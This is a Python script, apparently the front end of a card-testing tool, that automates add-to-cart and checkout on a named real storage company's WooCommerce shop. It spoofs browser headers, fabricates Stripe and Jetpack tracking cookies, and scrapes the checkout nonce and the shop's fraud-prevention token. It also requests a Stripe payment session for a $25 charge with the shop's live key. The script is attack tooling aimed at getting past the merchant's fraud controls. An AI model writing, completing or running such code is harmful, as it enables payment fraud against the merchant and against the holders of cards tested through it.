import requests
import random
import string
import uuid
import secrets
from bs4 import BeautifulSoup


def rand_hex(n):
    chars = "0123456789abcdef"
    return "".join(random.choice(chars) for _ in range(n))

def make_id(last_len):
    return f"{rand_hex(8)}-{rand_hex(4)}-{rand_hex(4)}-{rand_hex(4)}-{rand_hex(last_len)}"

def f_step(sc_u, sc_p, sf_s, u_a):
    cookies = {
    'tk_or': '%22%22',
    'tk_r3d': '%22%22',
    'tk_lr': '%22%22',
    }
    headers = {
    'accept': 'application/json, text/javascript, */*; q=0.01',
    'accept-language': 'en-US,en;q=0.9',
    'content-type': 'application/x-www-form-urlencoded; charset=UTF-8',
    'origin': 'https://affordabledowntownstorage.com',
    'priority': 'u=1, i',
    'referer': 'https://affordabledowntownstorage.com/index.php/shop/',
    'sec-ch-ua': sc_u,
    'sec-ch-ua-mobile': '?0',
    'sec-ch-ua-platform': sc_p,
    'sec-fetch-dest': 'empty',
    'sec-fetch-mode': 'cors',
    'sec-fetch-site': sf_s,
    'user-agent': u_a,
    'x-requested-with': 'XMLHttpRequest',
    # 'cookie': 'tk_or=%22%22; tk_r3d=%22%22; tk_lr=%22%22',
    }
    params = {
    'wc-ajax': 'add_to_cart',
    }
    data = {
    'product_sku': '',
    'product_id': '1282',
    'quantity': '1',
    }
    r = requests.post('https://affordabledowntownstorage.com/', params=params, cookies=cookies, headers=headers, data=data)
    cok = r.cookies.get_dict()
    c_hash = cok.get("woocommerce_cart_hash")
    wp_ses = cok.get("wp_woocommerce_session_b650511dde84b0487d4ab05416ce301d")
    s_mid = make_id(18)
    s_sid = make_id(18)
    sid = make_id(12)
    chars = string.ascii_letters + string.digits
    tk_ai = "".join(secrets.choice(chars) for _ in range(24))
    t_ai = "".join(secrets.choice(chars) for _ in range(24))



    return c_hash, wp_ses, s_mid, s_sid, sid, tk_ai, t_ai

def step_2(wp, has, tk_a, s_mid, s_sid, sid, t_a, scu, scp, sfs, ua):
    
    cookies = {
    'tk_or': '%22%22',
    'tk_r3d': '%22%22',
    'tk_lr': '%22%22',
    'woocommerce_items_in_cart': '1',
    'wp_woocommerce_session_b650511dde84b0487d4ab05416ce301d': wp,
    'woocommerce_cart_hash': has,
    'tk_ai': tk_a,
    'tk_qs': '',
    '__stripe_mid': s_mid,
    '__stripe_sid': s_sid,
    '__ssid': sid,
    'tk_ai': f'jetpack%3A{t_a}',
    }
    headers = {
    'accept': 'text/html,application/xhtml+xml,application/xml;q=0.9,image/jxl,image/avif,image/webp,image/apng,*/*;q=0.8,application/signed-exchange;v=b3;q=0.7',
    'accept-language': 'en-US,en;q=0.9',
    'cache-control': 'max-age=0',
    'priority': 'u=0, i',
    'referer': 'https://affordabledowntownstorage.com/index.php/cart/',
    'sec-ch-ua': scu,
    'sec-ch-ua-mobile': '?0',
    'sec-ch-ua-platform': scp,
    'sec-fetch-dest': 'document',
    'sec-fetch-mode': 'navigate',
    'sec-fetch-site': sfs,
    'sec-fetch-user': '?1',
    'upgrade-insecure-requests': '1',
    'user-agent': ua,
    # 'cookie': 'tk_or=%22%22; tk_r3d=%22%22; tk_lr=%22%22; woocommerce_items_in_cart=1; wp_woocommerce_session_b650511dde84b0487d4ab05416ce301d=t_19e10b5d401f24d20d97014addcade%7C%7C1795737055%7C%7C1795733455%7C%7C790516dd7fbe344248a2c47acd7751ee; woocommerce_cart_hash=48898ff4c653b38d80b393ba49c6fbb5; tk_ai=3Rrnx1HQ9MPfGC60R0AwBJsw; tk_qs=; __stripe_mid=f27ff779-e600-46fc-9ced-a1dac707c2338e6eb3; __stripe_sid=88fb4c61-c648-402f-8e7f-d43ccef8a967180f31; __ssid=6ac69748-11e6-45e9-84c1-a7cbe50fa7e3; tk_ai=jetpack%3A1u5PqLhrJDICouxnh7VDfjeE',
    }
    res = requests.get('https://affordabledowntownstorage.com/index.php/checkout/', cookies=cookies, headers=headers)
    soup = BeautifulSoup(res.text, "html.parser")
    wp_non = soup.find(id="woocommerce-process-checkout-nonce")
    if wp_non:
        w_no = wp_non.get("value")
        return w_no
    else:
        w_no = "Error"
        return w_no
        
        
        
        
def f_token(wp_s, c_h, t_ai, s_mid, ssid, tj, scu, scp, sfs, ua):
    cookies = {
        'tk_or': '%22%22',
        'tk_r3d': '%22%22',
        'tk_lr': '%22%22',
        'woocommerce_items_in_cart': '1',
        'wp_woocommerce_session_b650511dde84b0487d4ab05416ce301d': wp_s,
        'woocommerce_cart_hash': c_h,
        'tk_ai': t_ai,
        '__stripe_mid': s_mid,
        '__ssid': ssid,
        'tk_ai': f'jetpack%3A{tj}',
    }
    headers = {
        'authority': 'affordabledowntownstorage.com',
        'accept': 'text/html,application/xhtml+xml,application/xml;q=0.9,image/avif,image/webp,image/apng,*/*;q=0.8,application/signed-exchange;v=b3;q=0.7',
        'accept-language': 'en-US,en;q=0.9',
        'sec-ch-ua': scu,
        'sec-ch-ua-mobile': '?1',
        'sec-ch-ua-platform': scp,
        'sec-fetch-dest': 'document',
        'sec-fetch-mode': 'navigate',
        'sec-fetch-site': sfs,
        'sec-fetch-user': '?1',
        'upgrade-insecure-requests': '1',
        'user-agent': ua,
    }
    cat = requests.get('https://affordabledowntownstorage.com/index.php/cart/', cookies=cookies, headers=headers)
    soup = BeautifulSoup(cat.text, "html.parser")
    wp_non = soup.find(attrs={"name": "wcpay-fraud-prevention-token"})
    if wp_non:
        fraud = wp_non.get("value")
        return fraud
    else:
        fraud = "Error"
        return fraud


def js_data(scu, scp, sfs, ua):
    headers = {
        'authority': 'api.stripe.com',
        'accept': 'application/json',
        'accept-language': 'en-US,en;q=0.9',
        'content-type': 'application/x-www-form-urlencoded',
        'origin': 'https://js.stripe.com',
        'referer': 'https://js.stripe.com/',
        'sec-ch-ua': scu,
        'sec-ch-ua-mobile': '?1',
        'sec-ch-ua-platform': scp,
        'sec-fetch-dest': 'empty',
        'sec-fetch-mode': 'cors',
        'sec-fetch-site': sfs,
        'user-agent': ua,
    }
    ree = requests.get(
        'https://api.stripe.com/v1/elements/sessions?client_betas[0]=card_country_event_beta_1&deferred_intent[mode]=payment&deferred_intent[amount]=2500&deferred_intent[currency]=usd&deferred_intent[payment_method_types][0]=card&currency=usd&key=pk_live_51ETDmyFuiXB5oUVxaIafkGPnwuNcBxr1pXVhvLJ4BrWuiqfG6SldjatOGLQhuqXnDmgqwRA7tDoSFlbY4wFji7KR0079TvtxNs&_stripe_account=acct_1MBmOgC0W0a56EhF&elements_init_source=stripe.elements&referrer_host=affordabledowntownstorage.com&stripe_js_id=0d9ed2e5-4050-435f-865d-ca821292fc78&locale=en&browser_timezone=Asia%2FBangkok&type=deferred_intent',
        headers=headers
        )
    j = ree.json()
    if j:
    	con = j.get("config_id", "N/A")
    	ses = j.get("session_id", "N/A")
    	return con, ses





#for _ in range(2):
#        wpn, has, wp, s_mid, s_sid, sid, tk_a, t_a = step_2()
#        print(f"""
        
#        CART HASH: {has}

#        WP SESSION: {wp}
        
#        STRIPE_MID: {s_mid}
           
#        STRIPE_SID {s_sid}

#        SID: {sid}

  #      TK_AI {tk_a}
        
#        TK_ai {t_a}
        
#        WPN: {wpn}
      #  """)